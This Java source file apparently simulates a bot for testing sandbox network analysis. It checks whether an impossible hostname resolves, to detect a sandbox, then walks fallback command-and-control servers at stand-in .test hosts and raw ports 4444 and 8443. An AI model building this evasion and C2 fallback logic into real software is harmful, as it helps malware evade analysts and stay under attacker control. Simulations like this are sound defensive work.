package dev.javabyte.guest.sim;

import java.io.InputStream;
import java.net.ConnectException;
import java.net.HttpURLConnection;
import java.net.InetAddress;
import java.net.Socket;
import java.net.SocketTimeoutException;
import java.net.URL;
import java.net.UnknownHostException;
import java.nio.charset.StandardCharsets;

/**
 * Simulated bot with a list of servers: it first checks that a name which cannot exist does
 * not resolve (a sandbox that answers every lookup gives itself away), then walks its HTTP
 * servers until one answers, and falls back from one raw port to the next. Only a network in
 * which single hosts fail shows the whole list.
 */
public final class FallbackC2 {

    private static final String[] SERVERS = {"primary.c2.test", "backup1.c2.test", "backup2.c2.test"};

    public static void main(String[] args) throws Exception {
        try {
            InetAddress.getByName("zz-no-such-host-9f3a.invalid");
            System.out.println("nonsense name resolves: sandbox suspected, staying quiet");
            return;
        } catch (UnknownHostException expected) {
            System.out.println("resolver looks real");
        }

        for (String server : SERVERS) {
            long before = System.currentTimeMillis();
            try {
                HttpURLConnection connection = (HttpURLConnection) new URL("http://" + server + "/gate").openConnection();
                connection.setConnectTimeout(5_000);
                connection.getResponseCode();
                try (InputStream in = connection.getInputStream()) {
                    System.out.println("orders from " + server + ": " + new String(in.readAllBytes(), StandardCharsets.UTF_8));
                }
                break;
            } catch (UnknownHostException e) {
                System.out.println(server + ": no such host");
            } catch (SocketTimeoutException e) {
                System.out.println(server + ": timed out after " + (System.currentTimeMillis() - before) / 1000 + " s");
            } catch (ConnectException e) {
                System.out.println(server + ": " + e.getMessage());
            }
        }

        for (int port : new int[] {4444, 8443}) {
            try (Socket socket = new Socket("raw.c2.test", port)) {
                socket.getOutputStream().write(("HELLO " + port).getBytes(StandardCharsets.UTF_8));
                System.out.println("raw session on port " + port);
                break;
            } catch (ConnectException e) {
                System.out.println("raw port " + port + ": " + e.getMessage());
            }
        }
    }
}
